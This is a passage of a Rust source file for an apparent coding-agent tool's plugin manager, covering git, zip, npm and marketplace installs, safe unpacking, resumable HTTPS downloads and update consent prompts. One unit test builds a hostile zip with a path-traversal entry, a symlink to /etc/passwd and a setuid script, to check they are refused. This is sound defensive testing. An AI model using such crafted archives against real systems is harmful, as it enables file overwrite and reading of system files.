//! Plugins: commands, agents, skills, hooks and tool servers that travel together.
//!
//! A plugin is a directory in `~/.config/lokode/plugins/`, named by the directory, with a
//! `plugin.toml` and any of `commands/`, `agents/` and `skills/` beside it:
//!
//! ```toml
//! description = "the team's release routine"
//! version = "1.2.0"
//!
//! [hooks]
//! turn-end = "cargo fmt --check"
//!
//! [mcp.servers.tracker]
//! command = "tracker-mcp"
//! ```
//!
//! A plugin is installed with `lokode plugin install <git url>`, or by putting its directory there.
//! It is turned off by naming it in `[plugins] disabled`.
//! Plugins live in the user's configuration only: a project cannot bring one.
//!
//! What a plugin runs is shown before it is installed, and again when an update changes it.
//! Its hooks and its servers run with the user's rights.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use anyhow::{anyhow, bail, Context, Result};
use serde::Deserialize;

/// What a plugin's `plugin.toml` says.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(rename_all = "kebab-case", deny_unknown_fields)]
pub struct PluginFile {
    #[serde(default)]
    pub description: String,
    pub version: Option<String>,
    #[serde(default)]
    pub hooks: crate::config::HooksSection,
    #[serde(default)]
    pub mcp: crate::config::McpSection,
    #[serde(default)]
    pub lsp: crate::config::LspSection,
}

/// One plugin.
#[derive(Debug, Clone)]
pub struct Plugin {
    pub name: String,
    pub dir: PathBuf,
    pub file: PluginFile,
    /// Named in `[plugins] disabled`.
    pub disabled: bool,
}

impl Plugin {
    /// Its directory of `kind`: `commands`, `agents` or `skills`.
    pub fn dir_of(&self, kind: &str) -> PathBuf {
        self.dir.join(kind)
    }

    /// What it brings, counted, each kind it has once: `2 commands`, `1 hook`.
    pub fn brings(&self) -> Vec<String> {
        let count = |kind: &str| {
            std::fs::read_dir(self.dir_of(kind))
                .map(|e| e.flatten().count())
                .unwrap_or(0)
        };
        [
            ("command", count("commands")),
            ("agent", count("agents")),
            ("skill", count("skills")),
            ("hook", self.file.runs().len() - self.file.mcp.servers.len()),
            ("server", self.file.mcp.servers.len()),
        ]
        .into_iter()
        .filter(|(_, n)| *n > 0)
        .map(|(what, n)| format!("{n} {what}{}", if n > 1 { "s" } else { "" }))
        .collect()
    }
}

impl PluginFile {
    /// What it runs: each hook's command, by event, and each server's command or address.
    pub fn runs(&self) -> Vec<String> {
        let h = &self.hooks;
        let mut out: Vec<String> = [
            ("session-start", &h.session_start),
            ("prompt", &h.prompt),
            ("pre-tool", &h.pre_tool),
            ("post-tool", &h.post_tool),
            ("turn-end", &h.turn_end),
            ("agent-end", &h.agent_end),
            ("compact", &h.compact),
            ("session-end", &h.session_end),
            ("notification", &h.notification),
        ]
        .into_iter()
        .flat_map(|(event, hooks)| {
            hooks
                .iter()
                .map(move |hook| format!("hook {event}: {}", hook.command))
        })
        .collect();
        for (name, server) in &self.mcp.servers {
            let how = match (&server.command, &server.url) {
                (Some(command), _) => std::iter::once(command.as_str())
                    .chain(server.args.iter().map(String::as_str))
                    .collect::<Vec<_>>()
                    .join(" "),
                (None, Some(url)) => url.clone(),
                (None, None) => String::new(),
            };
            out.push(format!("server {name}: {how}"));
        }
        out
    }
}

/// Where plugins are installed.
pub fn home() -> Option<PathBuf> {
    crate::config::user_config_path().and_then(|p| p.parent().map(|d| d.join("plugins")))
}

/// The plugins installed under `home`, `disabled` naming those turned off.
/// Says what it could not read.
pub fn load_from(home: &Path, disabled: &[String]) -> (Vec<Plugin>, Vec<String>) {
    let mut out = Vec::new();
    let mut warnings = Vec::new();
    let Ok(entries) = std::fs::read_dir(home) else {
        return (out, warnings);
    };
    let mut dirs: Vec<PathBuf> = entries
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.join("plugin.toml").is_file() || crate::claude::is_plugin(p))
        .collect();
    dirs.sort();
    for dir in dirs {
        let name = dir
            .file_name()
            .map(|n| n.to_string_lossy().to_string())
            .unwrap_or_default();
        if !crate::frontmatter::is_name(&name) {
            warnings.push(format!(
                "the plugin {} is not named with letters, digits, - and _ only",
                dir.display()
            ));
            continue;
        }
        match file_of(&dir) {
            Ok((file, notes)) => {
                warnings.extend(notes.into_iter().map(|n| format!("the plugin {name}: {n}")));
                out.push(Plugin {
                    disabled: disabled.contains(&name),
                    name,
                    dir,
                    file,
                })
            }
            Err(why) => warnings.push(format!("the plugin {name}: {why}")),
        }
    }
    (out, warnings)
}

/// The plugins installed for this user, with those the user's configuration turns off marked so.
pub fn load() -> (Vec<Plugin>, Vec<String>) {
    let disabled = crate::config::user_config_path()
        .and_then(|p| crate::config::read(&p).ok().flatten())
        .map(|c| c.plugins.disabled)
        .unwrap_or_default();
    match home() {
        Some(home) => load_from(&home, &disabled),
        None => (Vec::new(), Vec::new()),
    }
}

/// The directories of `kind` of the plugins turned on.
pub fn dirs(kind: &str) -> Vec<PathBuf> {
    load()
        .0
        .into_iter()
        .filter(|p| !p.disabled)
        .map(|p| p.dir_of(kind))
        .collect()
}

/// What the plugins turned on add to the configuration.
#[derive(Default)]
pub struct Sections {
    pub hooks: crate::config::HooksSection,
    pub servers: BTreeMap<String, crate::config::McpServer>,
    pub lsp: BTreeMap<String, crate::config::LspServer>,
}

/// The hooks, the tool servers and the language servers of the plugins turned on.
/// A server keeps the name its plugin gave it, and the first plugin to use a name keeps it.
pub fn sections(plugins: &[Plugin]) -> Sections {
    let mut out = Sections::default();
    for p in plugins.iter().filter(|p| !p.disabled) {
        out.hooks = out.hooks.after(p.file.hooks.clone());
        for (name, server) in &p.file.mcp.servers {
            out.servers
                .entry(name.clone())
                .or_insert_with(|| server.clone());
        }
        for (name, server) in &p.file.lsp.servers {
            out.lsp
                .entry(name.clone())
                .or_insert_with(|| server.clone());
        }
    }
    out
}

/// Where a plugin is fetched before it is installed.
/// It is inside the plugins' directory, so it is moved into place without a copy.
/// It is one level down, so it is never loaded.
const FETCHING: &str = ".fetching";

/// The name a plugin from `source` is installed under, when none is given.
/// It is the last part of the source, without `.git`.
pub fn name_for(source: &str) -> Option<String> {
    let last = source
        .trim_end_matches('/')
        .rsplit(['/', ':'])
        .next()?
        .trim_end_matches(".git");
    crate::frontmatter::is_name(last).then(|| last.to_string())
}

/// Run git in `dir` with `args`, and say what it printed when it fails.
pub(crate) fn git(dir: &Path, args: &[&str]) -> Result<String> {
    let out = std::process::Command::new("git")
        .args(args)
        .current_dir(dir)
        .stdin(std::process::Stdio::inherit())
        .output()
        .context("running git")?;
    if !out.status.success() {
        bail!(
            "git {} failed: {}",
            args.first().copied().unwrap_or_default(),
            String::from_utf8_lossy(&out.stderr).trim()
        );
    }
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

/// What the plugin in `dir` brings, from its `plugin.toml` or, when it has none, from the layout
/// Claude Code's plugins have.
/// Says what it leaves out of the second.
fn file_of(dir: &Path) -> std::result::Result<(PluginFile, Vec<String>), String> {
    if dir.join("plugin.toml").is_file() {
        let text = std::fs::read_to_string(dir.join("plugin.toml")).map_err(|e| e.to_string())?;
        let file = toml::from_str::<PluginFile>(&text).map_err(|e| e.to_string())?;
        return Ok((file, Vec::new()));
    }
    if !crate::claude::is_plugin(dir) {
        return Err("it has no plugin.toml and holds nothing lokode reads".into());
    }
    let name = dir
        .file_name()
        .map(|n| n.to_string_lossy().to_string())
        .unwrap_or_default();
    let given = crate::config::user_config_path()
        .and_then(|p| crate::config::read(&p).ok().flatten())
        .and_then(|c| c.plugins.options.get(&name).cloned())
        .unwrap_or_default();
    let read = crate::claude::read_plugin(dir, &given)?;
    Ok((
        PluginFile {
            description: read.description,
            version: read.version,
            hooks: read.hooks,
            mcp: crate::config::McpSection {
                servers: read.servers,
            },
            lsp: crate::config::LspSection {
                enabled: None,
                servers: read.lsp,
            },
        },
        read.warnings,
    ))
}

/// Read the plugin in `dir`, named `name`.
fn read_plugin(dir: &Path, name: &str) -> Result<Plugin> {
    let (file, _) = file_of(dir).map_err(|e| anyhow!("{name}: {e}"))?;
    Ok(Plugin {
        name: name.to_string(),
        dir: dir.to_path_buf(),
        file,
        disabled: false,
    })
}

/// Install the plugin at the git `source` under `home`, named `name`.
/// `agree` is shown the plugin before it goes in place, and says whether it does.
pub fn install(
    home: &Path,
    source: &str,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<Option<Plugin>> {
    land(home, name, agree, |fetching| {
        git(
            fetching,
            &["clone", "--quiet", "--depth", "1", "--", source, name],
        )
        .map(|_| ())
    })
}

/// The file a plugin copied from a marketplace keeps its marketplace in.
pub const FROM_MARKET: &str = ".marketplace";

/// Install the plugin in the marketplace directory `dir` under `home`, named `name`, as `install`
/// does from git.
/// It keeps the name of `market`, to be updated from it.
pub fn install_dir(
    home: &Path,
    dir: &Path,
    market: &str,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<Option<Plugin>> {
    land(home, name, agree, |fetching| {
        let landing = fetching.join(name);
        copy_tree(dir, &landing)?;
        std::fs::write(landing.join(FROM_MARKET), market)?;
        Ok(())
    })
}

/// Fetch a plugin into the fetching directory with `fetch`, show it to `agree`, and put it in place
/// under `home` as `name` when agreed to.
fn land(
    home: &Path,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
    fetch: impl FnOnce(&Path) -> Result<()>,
) -> Result<Option<Plugin>> {
    if !crate::frontmatter::is_name(name) {
        bail!("a plugin is named with letters, digits, - and _ only, and {name} is not");
    }
    let target = home.join(name);
    if target.exists() {
        bail!(
            "{} is already there: lokode plugin update {name}",
            target.display()
        );
    }
    let fetching = home.join(FETCHING);
    std::fs::create_dir_all(&fetching)?;
    let landing = fetching.join(name);
    if landing.exists() {
        std::fs::remove_dir_all(&landing)?;
    }
    let fetched = fetch(&fetching).and_then(|_| read_plugin(&landing, name));
    let plugin = match fetched {
        Ok(p) => p,
        Err(e) => {
            let _ = std::fs::remove_dir_all(&landing);
            return Err(e);
        }
    };
    if !agree(&plugin) {
        std::fs::remove_dir_all(&landing)?;
        return Ok(None);
    }
    std::fs::rename(&landing, &target)?;
    let _ = std::fs::remove_dir(&fetching);
    read_plugin(&target, name).map(Some)
}

/// Copy the tree at `from` to `to`, leaving out git's directory and every link.
fn copy_tree(from: &Path, to: &Path) -> Result<()> {
    std::fs::create_dir_all(to)?;
    for entry in std::fs::read_dir(from)? {
        let entry = entry?;
        let kind = entry.file_type()?;
        let target = to.join(entry.file_name());
        if entry.file_name() == ".git" || kind.is_symlink() {
            continue;
        }
        if kind.is_dir() {
            copy_tree(&entry.path(), &target)?;
        } else {
            std::fs::copy(entry.path(), &target)?;
        }
    }
    Ok(())
}

/// The marketplace the installed plugin `name` was copied from, when it was.
pub fn market_of(home: &Path, name: &str) -> Option<String> {
    std::fs::read_to_string(home.join(name).join(FROM_MARKET))
        .ok()
        .map(|m| m.trim().to_string())
}

/// Put the plugin `source` names in `landing`, a directory that is not there yet.
pub fn fetch_into(source: &crate::marketplace::Source, landing: &Path) -> Result<()> {
    use crate::marketplace::Source;
    let beside = landing.parent().unwrap_or(landing);
    std::fs::create_dir_all(beside)?;
    let leaf = landing
        .file_name()
        .unwrap_or_default()
        .to_string_lossy()
        .to_string();
    let scratch_name = format!("{leaf}-source");
    let scratch = beside.join(&scratch_name);
    let _ = std::fs::remove_dir_all(&scratch);
    let done = (|| -> Result<()> {
        match source {
            Source::Dir(dir) => copy_tree(dir, landing),
            Source::Git(url) => {
                git(
                    beside,
                    &["clone", "--quiet", "--depth", "1", "--", url, &leaf],
                )?;
                Ok(())
            }
            Source::Subdir { url, path } => {
                if path.split('/').any(|p| p == "..") || path.starts_with('/') {
                    bail!("{path} leaves the repository");
                }
                git(
                    beside,
                    &["clone", "--quiet", "--depth", "1", "--", url, &scratch_name],
                )?;
                let real = scratch.join(path).canonicalize()?;
                if !real.starts_with(scratch.canonicalize()?) {
                    bail!("{path} leaves the repository");
                }
                copy_tree(&real, landing)
            }
            Source::Archive { url, sha256 } => {
                std::fs::create_dir_all(&scratch)?;
                let archive = scratch.join("archive.zip");
                download(url, sha256.as_deref(), &archive)?;
                let out = scratch.join("unpacked");
                unpack(&archive, &out)?;
                copy_tree(&single_root(&out), landing)
            }
            Source::Npm { package, version } => {
                std::fs::create_dir_all(&scratch)?;
                let spec = match version {
                    Some(v) => format!("{package}@{v}"),
                    None => package.clone(),
                };
                let packed = std::process::Command::new("npm")
                    .args(["pack", "--silent", "--pack-destination"])
                    .arg(&scratch)
                    .arg(&spec)
                    .current_dir(&scratch)
                    .output()
                    .context("running npm, which an npm plugin needs")?;
                if !packed.status.success() {
                    bail!(
                        "npm pack {spec}: {}",
                        String::from_utf8_lossy(&packed.stderr).trim()
                    );
                }
                let file = String::from_utf8_lossy(&packed.stdout)
                    .lines()
                    .last()
                    .unwrap_or_default()
                    .trim()
                    .to_string();
                let out = scratch.join("unpacked");
                std::fs::create_dir_all(&out)?;
                let extracted = std::process::Command::new("tar")
                    .arg("-xzf")
                    .arg(scratch.join(&file))
                    .arg("-C")
                    .arg(&out)
                    .output()?;
                if !extracted.status.success() {
                    bail!(
                        "tar {file}: {}",
                        String::from_utf8_lossy(&extracted.stderr).trim()
                    );
                }
                copy_tree(&single_root(&out), landing)
            }
        }
    })();
    let _ = std::fs::remove_dir_all(&scratch);
    done
}

/// Download the archive at `url` into the file `to`, over HTTPS.
///
/// A transfer cut short is taken up where it stopped, with a range request.
/// A server that ignores the range sends the whole archive again, and the file starts over.
/// The size the server declares bounds the file: a byte beyond it is refused.
///
/// A try that brings no byte counts against the attempts the backend client gets.
/// A try that brings bytes starts the count again.
/// The wait between 2 tries doubles as it does there.
///
/// The archive is refused when `sha256` is given and the file's digest differs.
fn download(url: &str, sha256: Option<&str>, to: &Path) -> Result<()> {
    use crate::backend::client::{BACKOFF_BASE, MAX_ATTEMPTS};
    // Over https, or over http to this machine.
    let local = url::Url::parse(url)
        .ok()
        .and_then(|u| u.host_str().map(|h| h == "localhost" || h == "127.0.0.1"))
        .unwrap_or(false);
    if !url.starts_with("https://") && !(local && url.starts_with("http://")) {
        bail!("{url} is not an https address");
    }
    let http = reqwest::Client::builder()
        .connect_timeout(crate::mcp::client::TIMEOUT)
        // A silence, not a duration: a large archive takes as long as it flows.
        .read_timeout(crate::backend::client::READ_TIMEOUT)
        .user_agent(concat!("lokode/", env!("CARGO_PKG_VERSION")))
        .build()?;
    // Opened to append: after `set_len(0)` the next write lands at the start.
    std::fs::File::create(to).with_context(|| to.display().to_string())?;
    let mut file = std::fs::OpenOptions::new().append(true).open(to)?;
    let runtime = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()?;
    runtime.block_on(async {
        let mut barren = 0;
        let mut delay = BACKOFF_BASE;
        loop {
            let failure = match transfer(&http, url, &mut file).await {
                Ok(Transfer::Complete) => break,
                Ok(Transfer::Cut { brought: true }) => {
                    barren = 0;
                    delay = BACKOFF_BASE;
                    tracing::warn!(url, "archive download cut, resuming");
                    continue;
                }
                Ok(Transfer::Cut { brought: false }) => anyhow!("the download was cut before a byte"),
                Err(Try::Again(e)) => e,
                Err(Try::Fatal(e)) => return Err(e),
            };
            barren += 1;
            if barren == MAX_ATTEMPTS {
                return Err(failure.context(format!("{url}: gave up after {MAX_ATTEMPTS} attempts")));
            }
            tracing::warn!(url, retry_in_ms = delay.as_millis(), why = %failure, "archive download failed");
            tokio::time::sleep(delay).await;
            delay *= 2;
        }
        Ok(())
    })?;
    drop(file);
    if let Some(want) = sha256 {
        use sha2::Digest;
        let mut hasher = sha2::Sha256::new();
        std::io::copy(&mut std::fs::File::open(to)?, &mut hasher)?;
        let got = format!("{:x}", hasher.finalize());
        if !got.eq_ignore_ascii_case(want) {
            bail!("{url} has the sha256 {got}, and its marketplace gives {want}");
        }
    }
    Ok(())
}

/// How one request of a download ended.
enum Transfer {
    /// The file holds the whole archive.
    Complete,
    /// The body stopped before its end, after bringing bytes or not.
    Cut { brought: bool },
}

/// Why a request of a download failed.
enum Try {
    /// A failure another request could get past: no connection, a silence, a busy server.
    Again(anyhow::Error),
    /// A refusal no other request changes.
    Fatal(anyhow::Error),
}

/// Ask `url` for what `file` does not hold yet and append it there.
async fn transfer(
    http: &reqwest::Client,
    url: &str,
    file: &mut std::fs::File,
) -> std::result::Result<Transfer, Try> {
    use futures::StreamExt;
    use reqwest::{header, StatusCode};
    use std::io::Write;
    let have = file.metadata().map_err(|e| Try::Fatal(e.into()))?.len();
    let mut request = http.get(url);
    if have > 0 {
        request = request.header(header::RANGE, format!("bytes={have}-"));
    }
    let resp = request
        .send()
        .await
        .map_err(|e| Try::Again(anyhow::Error::new(e).context(url.to_string())))?;
    let status = resp.status();
    // The range `resp` holds: where it starts in the archive, and the archive's size.
    let range = resp
        .headers()
        .get(header::CONTENT_RANGE)
        .and_then(|v| v.to_str().ok())
        .and_then(content_range);
    let (from, total) = match status {
        StatusCode::PARTIAL_CONTENT if have > 0 => match range {
            Some((Some(from), total)) => (from, total),
            _ => {
                return Err(Try::Fatal(anyhow!(
                    "{url} sent a part without saying which"
                )))
            }
        },
        StatusCode::RANGE_NOT_SATISFIABLE if have > 0 => {
            return match range {
                Some((None, Some(total))) if total == have => Ok(Transfer::Complete),
                // The archive changed under the download: it starts over.
                _ => {
                    file.set_len(0).map_err(|e| Try::Fatal(e.into()))?;
                    Ok(Transfer::Cut { brought: false })
                }
            };
        }
        s if s.is_success() => (0, resp.content_length()),
        s if s.is_server_error()
            || s == StatusCode::TOO_MANY_REQUESTS
            || s == StatusCode::REQUEST_TIMEOUT =>
        {
            return Err(Try::Again(anyhow!("{url} answered {s}")));
        }
        s => return Err(Try::Fatal(anyhow!("{url} answered {s}"))),
    };
    if from != have {
        file.set_len(0).map_err(|e| Try::Fatal(e.into()))?;
        if from != 0 {
            return Ok(Transfer::Cut { brought: false });
        }
    }
    let mut held = from;
    let mut body = resp.bytes_stream();
    while let Some(chunk) = body.next().await {
        let Ok(chunk) = chunk else {
            return Ok(Transfer::Cut {
                brought: held > from,
            });
        };
        held += chunk.len() as u64;
        if let Some(total) = total.filter(|t| held > *t) {
            return Err(Try::Fatal(anyhow!(
                "{url} sends more than the {total} bytes it declares"
            )));
        }
        file.write_all(&chunk).map_err(|e| Try::Fatal(e.into()))?;
    }
    match total {
        Some(total) if held < total => Ok(Transfer::Cut {
            brought: held > from,
        }),
        _ => Ok(Transfer::Complete),
    }
}

/// The start and the full size a `Content-Range` header names.
/// `bytes 100-199/1000` is the part from 100 of 1000 bytes.
/// `bytes */1000` names the size alone, and `bytes 100-199/*` the start alone.
fn content_range(value: &str) -> Option<(Option<u64>, Option<u64>)> {
    let (span, total) = value.strip_prefix("bytes ")?.split_once('/')?;
    let total = match total {
        "*" => None,
        t => Some(t.parse().ok()?),
    };
    let from = match span {
        "*" => None,
        s => Some(s.split_once('-')?.0.parse().ok()?),
    };
    Some((from, total))
}

/// Unpack the zip archive in the file `archive` into `to`, refusing any name that would leave it.
fn unpack(archive: &Path, to: &Path) -> Result<()> {
    std::fs::create_dir_all(to)?;
    let mut archive = zip::ZipArchive::new(std::fs::File::open(archive)?)?;
    for at in 0..archive.len() {
        let mut entry = archive.by_index(at)?;
        // Ordinary files and directories only, named inside `to`.
        // A link or a name that leaves it is not a part of a plugin.
        let Some(name) = entry.enclosed_name() else {
            continue;
        };
        if entry.is_symlink() {
            continue;
        }
        let target = to.join(name);
        if entry.is_dir() {
            std::fs::create_dir_all(&target)?;
            continue;
        }
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::io::copy(&mut entry, &mut std::fs::File::create(&target)?)?;
        // Readable, and runnable when the archive says so.
        // The special bits the archive may carry are never kept.
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let runnable = entry.unix_mode().is_some_and(|m| m & 0o111 != 0);
            std::fs::set_permissions(
                &target,
                std::fs::Permissions::from_mode(if runnable { 0o755 } else { 0o644 }),
            )?;
        }
    }
    Ok(())
}

/// The directory a tree is really kept in.
/// It is the one entry beneath `dir` when that is all there is, as in an archive of a repository.
/// Otherwise it is `dir` itself.
fn single_root(dir: &Path) -> PathBuf {
    let entries: Vec<PathBuf> = std::fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .map(|e| e.path())
        .collect();
    match entries.as_slice() {
        [one] if one.is_dir() => one.clone(),
        _ => dir.to_path_buf(),
    }
}

/// Install the plugin `source` names under `home`, named `name`.
/// It keeps the name of `market`, to be updated from it.
pub fn install_source(
    home: &Path,
    source: &crate::marketplace::Source,
    market: &str,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<Option<Plugin>> {
    land(home, name, agree, |fetching| {
        let landing = fetching.join(name);
        fetch_into(source, &landing)?;
        std::fs::write(landing.join(FROM_MARKET), market)?;
        Ok(())
    })
}

/// Bring the plugin `name` under `home` to what `source` holds now, asking `agree` as `update`
/// does.
/// Says what changed.
pub fn update_source(
    home: &Path,
    source: &crate::marketplace::Source,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<String> {
    update_with(home, name, |landing| fetch_into(source, landing), agree)
}

/// Bring the plugin `name` under `home` to what the marketplace directory `dir` holds now, asking
/// `agree` as `update` does.
/// Says what changed.
pub fn update_from_dir(
    home: &Path,
    dir: &Path,
    name: &str,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<String> {
    update_with(home, name, |landing| copy_tree(dir, landing), agree)
}

fn update_with(
    home: &Path,
    name: &str,
    fetch: impl FnOnce(&Path) -> Result<()>,
    agree: impl FnOnce(&Plugin) -> bool,
) -> Result<String> {
    let installed = home.join(name);
    let before = read_plugin(&installed, name)?;
    let market = market_of(home, name).unwrap_or_default();
    let fetching = home.join(FETCHING);
    let landing = fetching.join(name);
    if landing.exists() {
        std::fs::remove_dir_all(&landing)?;
    }
    if let Err(e) = fetch(&landing) {
        let _ = std::fs::remove_dir_all(&landing);
        let _ = std::fs::remove_dir(&fetching);
        return Err(e);
    }
    std::fs::write(landing.join(FROM_MARKET), &market)?;
    let after = read_plugin(&landing, name)?;
    if same_tree(&installed, &landing) {
        std::fs::remove_dir_all(&landing)?;
        let _ = std::fs::remove_dir(&fetching);
        return Ok(format!("{name} is up to date"));
    }
    if after.file.runs() != before.file.runs() && !agree(&after) {
        std::fs::remove_dir_all(&landing)?;
        let _ = std::fs::remove_dir(&fetching);
        return Ok(format!("{name} left as it was"));
    }
    std::fs::remove_dir_all(&installed)?;
    std::fs::rename(&landing, &installed)?;
    let _ = std::fs::remove_dir(&fetching);
    Ok(format!("{name} updated from {market}"))
}

/// Whether the trees at `a` and `b` hold the same files with the same contents.
fn same_tree(a: &Path, b: &Path) -> bool {
    fn files(root: &Path) -> Vec<(PathBuf, Vec<u8>)> {
        let mut out = Vec::new();
        let mut stack = vec![root.to_path_buf()];
        while let Some(dir) = stack.pop() {
            for entry in std::fs::read_dir(&dir).into_iter().flatten().flatten() {
                let path = entry.path();
                if path.is_dir() {
                    stack.push(path);
                } else if let Ok(bytes) = std::fs::read(&path) {
                    out.push((
                        path.strip_prefix(root).unwrap_or(&path).to_path_buf(),
                        bytes,
                    ));
                }
            }
        }
        out.sort();
        out
    }
    files(a) == files(b)
}

/// Bring the installed plugin `name` under `home` up to its source.
/// `agree` is shown the plugin as it would be when it runs something new, and says whether to take
/// it.
/// Says what changed.
pub fn update(home: &Path, name: &str, agree: impl FnOnce(&Plugin) -> bool) -> Result<String> {
    let dir = home.join(name);
    let before = read_plugin(&dir, name)?;
    if !dir.join(".git").exists() {
        bail!("{name} was not installed from git, so there is nothing to update it from");
    }
    git(&dir, &["fetch", "--quiet", "--depth", "1", "origin"])?;
    let head = git(&dir, &["rev-parse", "HEAD"])?;
    let fetched = git(&dir, &["rev-parse", "FETCH_HEAD"])?;
    if head == fetched {
        return Ok(format!("{name} is up to date"));
    }
    // What the update would be, unpacked beside the plugin to read what it runs.
    let unpacked = home.join(FETCHING).join(format!("{name}-update"));
    let _ = std::fs::remove_dir_all(&unpacked);
    std::fs::create_dir_all(&unpacked)?;
    let archived = std::process::Command::new("sh")
        .arg("-c")
        .arg("git archive FETCH_HEAD | tar -x -C \"$1\"")
        .arg("sh")
        .arg(&unpacked)
        .current_dir(&dir)
        .output()?;
    let read = match archived.status.success() {
        true => file_of(&unpacked).map_err(|e| anyhow!("{name}: {e}")),
        false => Err(anyhow!(
            "{name}: could not read what the update holds: {}",
            String::from_utf8_lossy(&archived.stderr).trim()
        )),
    };
    let _ = std::fs::remove_dir_all(&unpacked);
    let _ = std::fs::remove_dir(home.join(FETCHING));
    let after = Plugin {
        file: read?.0,
        ..before.clone()
    };
    if after.file.runs() != before.file.runs() && !agree(&after) {
        return Ok(format!("{name} left as it was"));
    }
    git(&dir, &["checkout", "--quiet", "--detach", "FETCH_HEAD"])?;
    Ok(format!(
        "{name} updated to {}",
        fetched.get(..12).unwrap_or(&fetched)
    ))
}

/// Take the installed plugin `name` out of `home`.
pub fn remove(home: &Path, name: &str) -> Result<()> {
    if !crate::frontmatter::is_name(name) {
        bail!("no plugin is called {name}");
    }
    let dir = home.join(name);
    // Only a plugin: a directory there without its file is not ours to delete.
    read_plugin(&dir, name)?;
    std::fs::remove_dir_all(&dir).with_context(|| dir.display().to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn put(home: &Path, name: &str, toml: &str) -> PathBuf {
        let dir = home.join(name);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("plugin.toml"), toml).unwrap();
        dir
    }

    /// A plugin is read with what it brings.
    /// One turned off is marked.
    /// One that cannot be read is said.
    #[test]
    fn plugins_are_read_and_turned_off_by_name() {
        let home = tempfile::tempdir().unwrap();
        put(
            home.path(),
            "release",
            "description = \"releases\"\nversion = \"1.0\"\n[hooks]\nturn-end = \"fmt\"\n\
             [mcp.servers.tracker]\ncommand = \"tracker\"\n",
        );
        put(home.path(), "noisy", "[hooks]\nprompt = \"echo hi\"\n");
        put(home.path(), "broken", "colour = \"red\"\n");
        let (plugins, warnings) = load_from(home.path(), &["noisy".to_string()]);
        let names: Vec<_> = plugins
            .iter()
            .map(|p| (p.name.as_str(), p.disabled))
            .collect();
        assert_eq!(names, [("noisy", true), ("release", false)]);
        assert_eq!(warnings.len(), 1, "{warnings:?}");
        let added = sections(&plugins);
        assert_eq!(added.hooks.turn_end.len(), 1);
        assert!(added.hooks.prompt.is_empty());
        assert!(added.servers.contains_key("tracker"));
    }

    /// The name comes from the end of the source, without `.git`.
    #[test]
    fn a_plugin_is_named_by_its_source() {
        assert_eq!(
            name_for("https://example.com/team/release.git").as_deref(),
            Some("release")
        );
        assert_eq!(name_for("git@example.com:team/fmt").as_deref(), Some("fmt"));
        assert_eq!(name_for("/srv/plugins/lint/").as_deref(), Some("lint"));
        assert_eq!(name_for("https://example.com/a b"), None);
    }

    /// An archive is unpacked as ordinary files.
    /// A link and a name that leaves the directory are left out.
    /// The special permission bits are not kept.
    #[test]
    fn an_archive_is_unpacked_safely() {
        use std::io::Write;
        let mut bytes = Vec::new();
        {
            let mut zip = zip::ZipWriter::new(std::io::Cursor::new(&mut bytes));
            let plain = zip::write::SimpleFileOptions::default();
            zip.start_file("plug/plugin.toml", plain).unwrap();
            zip.write_all(b"description = \"z\"\n").unwrap();
            zip.start_file("plug/run.sh", plain.unix_permissions(0o4755))
                .unwrap();
            zip.write_all(b"#!/bin/sh\n").unwrap();
            zip.start_file("../escape.txt", plain).unwrap();
            zip.write_all(b"out").unwrap();
            zip.add_symlink("plug/link", "/etc/passwd", plain).unwrap();
            zip.finish().unwrap();
        }
        let dir = tempfile::tempdir().unwrap();
        let to = dir.path().join("out");
        let archive = dir.path().join("archive.zip");
        std::fs::write(&archive, &bytes).unwrap();
        unpack(&archive, &to).unwrap();
        assert!(to.join("plug/plugin.toml").is_file());
        assert!(!dir.path().join("escape.txt").exists());
        assert!(!to.join("plug/link").exists());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(to.join("plug/run.sh"))
                .unwrap()
                .permissions()
                .mode();
            assert_eq!(mode & 0o7777, 0o755, "{mode:o}");
        }
        assert_eq!(single_root(&to), to.join("plug"));
    }

    /// A server on this machine that answers its requests in turn with `answers` and hangs up
    /// after each.
    /// It gives back its address and the head of each request it read.
    fn serve(answers: Vec<Vec<u8>>) -> (String, std::sync::mpsc::Receiver<String>) {
        use std::io::{Read, Write};
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let base = format!("http://{}", listener.local_addr().unwrap());
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            for answer in answers {
                let (mut sock, _) = listener.accept().unwrap();
                let mut head = Vec::new();
                let mut byte = [0u8; 1];
                while !head.ends_with(b"\r\n\r\n") && sock.read(&mut byte).unwrap() == 1 {
                    head.push(byte[0]);
                }
                let _ = tx.send(String::from_utf8_lossy(&head).to_ascii_lowercase());
                let _ = sock.write_all(&answer);
                let _ = sock.flush();
            }
        });
        (base, rx)
    }

    fn answer(head: &str, body: &[u8]) -> Vec<u8> {
        let mut out = head.replace('\n', "\r\n").into_bytes();
        out.extend_from_slice(b"\r\n");
        out.extend_from_slice(body);
        out
    }

    /// A zip archive holding a plugin in a directory of its own.
    fn plugin_zip() -> Vec<u8> {
        use std::io::Write;
        let mut bytes = Vec::new();
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(&mut bytes));
        let plain = zip::write::SimpleFileOptions::default()
            .compression_method(zip::CompressionMethod::Stored);
        zip.start_file("notes/plugin.toml", plain).unwrap();
        zip.write_all(b"description = \"notes\"\n").unwrap();
        zip.start_file("notes/commands/note.md", plain).unwrap();
        zip.write_all(&[b'n'; 4096]).unwrap();
        zip.finish().unwrap();
        bytes
    }

    fn sha256_of(bytes: &[u8]) -> String {
        use sha2::Digest;
